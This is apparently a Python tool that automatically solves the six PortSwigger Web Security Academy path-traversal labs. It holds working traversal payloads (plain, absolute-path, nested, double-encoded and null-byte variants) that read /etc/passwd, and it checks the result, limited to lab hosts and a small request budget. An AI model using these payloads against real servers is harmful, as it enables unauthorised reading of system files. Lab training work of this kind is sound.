"""Restricted PortSwigger Web Security Academy path-traversal lab runner.

This module is intentionally limited to HTTPS lab-instance hosts under
web-security-academy.net. It sends bounded GET requests only, does not follow
redirects, and records only proof that the lab's /etc/passwd objective was met.
"""
from __future__ import annotations

import gzip
import html
import json
import re
import ssl
import time
import urllib.error
import urllib.parse
import urllib.request
import zlib
from dataclasses import asdict, dataclass, field
from html.parser import HTMLParser
from pathlib import Path

ACADEMY_SUFFIX = ".web-security-academy.net"
USER_AGENT = "InclusionGuard/2.3.0 (+authorized PortSwigger Web Security Academy lab testing)"
MAX_RESPONSE_BYTES = 2_000_000
PASSWD_RE = re.compile(rb"(?m)^root:[^:\r\n]*:0:0:")


class AcademyScopeError(ValueError):
    """Raised when a request falls outside an individual Academy lab origin."""


@dataclass(frozen=True)
class LabTechnique:
    key: str
    title: str
    payload: str
    academy_slug: str
    rationale: str


# Exact solution values documented by PortSwigger for the six Path Traversal labs.
# These are used only by the Academy runner, which enforces the lab-host allowlist.
TECHNIQUES: tuple[LabTechnique, ...] = (
    LabTechnique(
        "simple-case",
        "File path traversal, simple case",
        "../../../etc/passwd",
        "lab-simple",
        "Unfiltered relative path traversal.",
    ),
    LabTechnique(
        "absolute-path-bypass",
        "Traversal sequences blocked with absolute path bypass",
        "/etc/passwd",
        "lab-absolute-path-bypass",
        "Use an absolute path when traversal sequences are blocked.",
    ),
    LabTechnique(
        "non-recursive-strip",
        "Traversal sequences stripped non-recursively",
        "....//....//....//etc/passwd",
        "lab-sequences-stripped-non-recursively",
        "Nested traversal sequences survive a single non-recursive removal pass.",
    ),
    LabTechnique(
        "superfluous-url-decode",
        "Traversal sequences stripped with superfluous URL-decode",
        "..%252f..%252f..%252fetc/passwd",
        "lab-superfluous-url-decode",
        "Double-encoded separators survive filtering before a later URL decode.",
    ),
    LabTechnique(
        "required-path-prefix",
        "Validation of start of path",
        "/var/www/images/../../../etc/passwd",
        "lab-validate-start-of-path",
        "Preserve the required path prefix while traversing out of its directory.",
    ),
    LabTechnique(
        "null-byte-extension-check",
        "Validation of file extension with null byte bypass",
        "../../../etc/passwd%00.png",
        "lab-validate-file-extension-null-byte-bypass",
        "A URL-encoded NUL precedes the required image extension.",
    ),
)
TECHNIQUE_BY_KEY = {item.key: item for item in TECHNIQUES}


@dataclass
class TechniqueResult:
    technique: str
    title: str
    parameter: str
    endpoint: str
    http_status: int | None
    response_bytes: int
    verified: bool
    evidence: str


@dataclass
class AcademyReport:
    target: str
    mode: str = "portswigger-path-traversal-labs"
    requests_sent: int = 0
    discovered_endpoint: str | None = None
    discovered_parameter: str | None = None
    selected_lab: str = "auto"
    successful_technique: str | None = None
    passwd_disclosure_verified: bool = False
    lab_banner_confirmed: bool | None = None
    results: list[TechniqueResult] = field(default_factory=list)
    notes: list[str] = field(default_factory=list)

    def to_json(self) -> str:
        return json.dumps(asdict(self), indent=2, ensure_ascii=False)


class ImageParser(HTMLParser):
    """Extract candidate image sources from an Academy product page."""

    def __init__(self) -> None:
        super().__init__(convert_charrefs=True)
        self.sources: list[str] = []

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        if tag.lower() == "img":
            attributes = dict(attrs)
            source = attributes.get("src") or attributes.get("data-src")
            if source:
                self.sources.append(html.unescape(source.strip()))


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    """Prevent the HTTP client from leaving the exact authorized lab origin."""

    def redirect_request(self, req, fp, code, msg, headers, newurl):  # noqa: ANN001
        return None


def validate_academy_url(url: str) -> urllib.parse.ParseResult:
    """Accept HTTPS URLs on an individual *.web-security-academy.net host."""
    try:
        parsed = urllib.parse.urlsplit(url)
        host = (parsed.hostname or "").lower().rstrip(".")
        port = parsed.port
    except ValueError as exc:
        raise AcademyScopeError(f"Invalid Academy URL: {exc}") from exc

    if parsed.scheme.lower() != "https" or not host.endswith(ACADEMY_SUFFIX):
        raise AcademyScopeError(
            "Academy mode only accepts HTTPS lab instances under "
            "*.web-security-academy.net. Launch your own lab and use its instance URL."
        )
    if host == "web-security-academy.net" or parsed.username or parsed.password:
        raise AcademyScopeError("Provide one individual lab hostname without embedded credentials.")
    if port not in (None, 443):
        raise AcademyScopeError("Academy mode only permits HTTPS port 443.")
    if parsed.fragment:
        parsed = parsed._replace(fragment="")
    return parsed


def _same_origin(base: urllib.parse.ParseResult, candidate: str) -> str | None:
    """Resolve a candidate and return it only when it has the exact lab origin."""
    joined = urllib.parse.urljoin(base.geturl(), candidate)
    try:
        parsed = validate_academy_url(joined)
    except (ValueError, AcademyScopeError):
        return None
    if (parsed.hostname or "").lower() != (base.hostname or "").lower():
        return None
    return urllib.parse.urlunsplit((parsed.scheme, parsed.netloc, parsed.path or "/", parsed.query, ""))


def _build_payload_url(endpoint_url: str, parameter: str, payload: str) -> str:
    """Substitute one query value without destroying deliberate %xx encodings.

    urllib.parse.urlencode() would turn '%' into '%25' and change the semantics
    of the Academy's double-encoding and null-byte exercises. This builder
    encodes the other query values normally while preserving payload escapes.
    """
    parsed = urllib.parse.urlsplit(endpoint_url)
    pairs = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
    pairs = [(key, value) for key, value in pairs if key != parameter]
    encoded_pairs = [
        f"{urllib.parse.quote(key, safe='')}={urllib.parse.quote(value, safe='')}"
        for key, value in pairs
    ]
    encoded_name = urllib.parse.quote(parameter, safe="")
    encoded_value = urllib.parse.quote(payload, safe="/.%")
    encoded_pairs.append(f"{encoded_name}={encoded_value}")
    return urllib.parse.urlunsplit(
        (parsed.scheme, parsed.netloc, parsed.path or "/", "&".join(encoded_pairs), "")
    )


def _decode_body(body: bytes, content_encoding: str) -> bytes:
    encoding = (content_encoding or "").lower().strip()
    try:
        if encoding == "gzip":
            return gzip.decompress(body)
        if encoding == "deflate":
            return zlib.decompress(body)
    except (OSError, EOFError, zlib.error):
        return body
    return body


class AcademyRunner:
    """Run the six known read-file checks against one active Academy lab."""

    def __init__(
        self,
        *,
        target: str,
        parameter: str | None = None,
        endpoint: str | None = None,
        lab: str = "auto",
        delay: float = 0.35,
        timeout: float = 12.0,
        stop_on_success: bool = True,
        cookie: str | None = None,
    ) -> None:
        self.base = validate_academy_url(target)
        self.origin = (self.base.scheme, self.base.hostname, self.base.port or 443)
        self.parameter_override = parameter
        self.endpoint_override = endpoint
        self.lab = lab
        self.delay = max(0.0, min(float(delay), 3.0))
        self.timeout = max(2.0, min(float(timeout), 25.0))
        self.stop_on_success = stop_on_success
        self.cookie = cookie.strip() if cookie else None
        self.requests_sent = 0

        if lab != "auto" and lab not in TECHNIQUE_BY_KEY:
            raise ValueError(f"Unknown lab key '{lab}'. Choose auto or one of: {', '.join(TECHNIQUE_BY_KEY)}")
        if parameter and (len(parameter) > 100 or not re.fullmatch(r"[A-Za-z0-9_.\[\]-]+", parameter)):
            raise ValueError("Parameter name contains unsupported characters.")
        if self.cookie and ("\r" in self.cookie or "\n" in self.cookie):
            raise ValueError("Cookie header must not contain newline characters.")

        self.opener = urllib.request.build_opener(
            _NoRedirect(), urllib.request.HTTPSHandler(context=ssl.create_default_context())
        )

    def _request(self, url: str) -> tuple[int | None, str, bytes]:
        parsed = validate_academy_url(url)
        if (parsed.scheme, parsed.hostname, parsed.port or 443) != self.origin:
            raise AcademyScopeError("Refusing a request outside the exact active lab origin.")
        if self.requests_sent >= 10:
            raise RuntimeError("Internal request budget reached (10 requests maximum per run).")

        headers = {
            "User-Agent": USER_AGENT,
            "Accept": "text/html, text/plain, image/*;q=0.8, */*;q=0.5",
            "Accept-Encoding": "identity",
            "Connection": "close",
        }
        if self.cookie:
            headers["Cookie"] = self.cookie
        request = urllib.request.Request(url, headers=headers, method="GET")
        self.requests_sent += 1
        if self.delay:
            time.sleep(self.delay)
        try:
            with self.opener.open(request, timeout=self.timeout) as response:
                content_type = response.headers.get("Content-Type", "")
                content_encoding = response.headers.get("Content-Encoding", "")
                body = response.read(MAX_RESPONSE_BYTES + 1)[:MAX_RESPONSE_BYTES]
                return response.status, content_type, _decode_body(body, content_encoding)
        except urllib.error.HTTPError as exc:
            try:
                body = exc.read(MAX_RESPONSE_BYTES + 1)[:MAX_RESPONSE_BYTES]
                content_type = exc.headers.get("Content-Type", "") if exc.headers else ""
                content_encoding = exc.headers.get("Content-Encoding", "") if exc.headers else ""
                body = _decode_body(body, content_encoding)
            except Exception:
                body, content_type = b"", ""
            return exc.code, content_type, body
        except (urllib.error.URLError, TimeoutError, OSError):
            return None, "", b""

    def _discover_image_endpoint(self, page_body: bytes) -> tuple[str, str] | None:
        parser = ImageParser()
        parser.feed(page_body.decode("utf-8", errors="replace"))
        conventional = {"filename", "file", "path", "image", "img"}
        candidates: list[tuple[int, str, str]] = []
        for source in parser.sources:
            candidate = _same_origin(self.base, source)
            if not candidate:
                continue
            parsed = urllib.parse.urlsplit(candidate)
            params = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
            if not params:
                continue
            keys = [key for key, _ in params]
            selected = next((key for key in keys if key.lower() in conventional), keys[0])
            # Prefer the standard Academy /image route and a filename-like key.
            score = (10 if parsed.path.rstrip("/").endswith("/image") else 0)
            score += 5 if selected.lower() in conventional else 0
            candidates.append((score, candidate, selected))
        if not candidates:
            return None
        _, endpoint, selected_parameter = max(candidates, key=lambda row: row[0])
        return endpoint, selected_parameter

    @staticmethod
    def _is_passwd(body: bytes) -> bool:
        return bool(PASSWD_RE.search(body))

    @staticmethod
    def _banner_solved(body: bytes) -> bool | None:
        text = body.decode("utf-8", errors="ignore")
        patterns = (
            r"is-solved",
            r'data-lab-status=[\"\']solved[\"\']',
            r"you\s+solved\s+the\s+lab",
            r"lab\s+status\s*[:=]\s*solved",
        )
        return True if any(re.search(pattern, text, flags=re.I) for pattern in patterns) else None

    def _select_endpoint(self, report: AcademyReport) -> tuple[str, str]:
        if self.endpoint_override:
            endpoint = _same_origin(self.base, self.endpoint_override)
            if not endpoint:
                raise AcademyScopeError("--endpoint must resolve to the exact lab-instance origin.")
            parameter = self.parameter_override or self._parameter_from_url(endpoint) or "filename"
            report.notes.append("Using the explicitly supplied image endpoint.")
            return endpoint, parameter

        # A direct URL with an existing query parameter is a valid target even if
        # its route is not literally named /image.
        base_parts = urllib.parse.urlsplit(self.base.geturl())
        base_query_keys = {key for key, _ in urllib.parse.parse_qsl(base_parts.query, keep_blank_values=True)}
        is_image_route = base_parts.path.rstrip("/").lower().endswith("/image")
        direct_parameter = self.parameter_override if self.parameter_override in base_query_keys else self._parameter_from_url(self.base.geturl())
        if direct_parameter and base_parts.query:
            report.notes.append("Using the direct endpoint URL supplied on the command line.")
            return self.base.geturl(), direct_parameter
        if is_image_route and self.parameter_override:
            report.notes.append("Using the explicitly supplied image route and parameter.")
            return self.base.geturl(), self.parameter_override

        status, content_type, body = self._request(self.base.geturl())
        if status is None:
            raise RuntimeError("Could not fetch the lab page. Check that the active lab instance is reachable.")
        if status in {401, 403, 429, 503}:
            raise RuntimeError(
                f"The lab landing page returned HTTP {status}. Check the lab session and try again later."
            )
        discovered = self._discover_image_endpoint(body)
        if not discovered:
            raise RuntimeError(
                "Could not discover an image URL with a filename-like query parameter. "
                "Inspect the product-image request in your browser/Burp, then retry with "
                "--endpoint /image --param filename."
            )
        endpoint, parameter = discovered
        if self.parameter_override:
            parameter = self.parameter_override
        report.notes.append("Image endpoint and filename parameter discovered from product-page HTML.")
        return endpoint, parameter

    @staticmethod
    def _parameter_from_url(url: str) -> str | None:
        pairs = urllib.parse.parse_qsl(urllib.parse.urlsplit(url).query, keep_blank_values=True)
        if not pairs:
            return None
        preferred = {"filename", "file", "path", "image", "img"}
        return next((key for key, _ in pairs if key.lower() in preferred), None)

    def run(self) -> AcademyReport:
        report = AcademyReport(target=self.base.geturl(), selected_lab=self.lab)
        endpoint, parameter = self._select_endpoint(report)
        report.discovered_endpoint = urllib.parse.urlsplit(endpoint).path or "/"
        report.discovered_parameter = parameter

        techniques = (TECHNIQUE_BY_KEY[self.lab],) if self.lab != "auto" else TECHNIQUES
        for technique in techniques:
            probe_url = _build_payload_url(endpoint, parameter, technique.payload)
            status, content_type, body = self._request(probe_url)
            verified = status == 200 and self._is_passwd(body)
            report.results.append(
                TechniqueResult(
                    technique=technique.key,
                    title=technique.title,
                    parameter=parameter,
                    endpoint=report.discovered_endpoint,
                    http_status=status,
                    response_bytes=len(body),
                    verified=verified,
                    evidence=(
                        "Linux /etc/passwd root-entry marker verified. Response content was not saved."
                        if verified
                        else "Expected /etc/passwd root-entry marker was not observed."
                    ),
                )
            )
            if status == 429:
                report.notes.append("The lab returned HTTP 429 (rate limited); stop and retry later with a longer delay.")
                break
            if verified:
                report.passwd_disclosure_verified = True
                report.successful_technique = technique.key
                if self.stop_on_success:
                    break

        if report.passwd_disclosure_verified:
            # One extra GET is used only to check the Academy's solved indicator.
            if self.requests_sent < 10:
                status, content_type, body = self._request(self.base.geturl())
                report.lab_banner_confirmed = self._banner_solved(body) if status == 200 else None
            if report.lab_banner_confirmed:
                report.notes.append("The Academy page also exposed a recognized solved-state marker.")
            else:
                report.notes.append(
                    "File-read objective verified. The solved banner was not recognized automatically; "
                    "confirm the status in the Academy page."
                )
        else:
            report.notes.append(
                "No tested technique returned the expected passwd marker. Verify the active instance, "
                "image endpoint, parameter name, and lab type. A negative result is not proof of safety."
            )
        report.requests_sent = self.requests_sent
        return report


def run_to_file(runner: AcademyRunner, output: Path) -> AcademyReport:
    report = runner.run()
    output.parent.mkdir(parents=True, exist_ok=True)
    output.write_text(report.to_json() + "\n", encoding="utf-8")
    return report
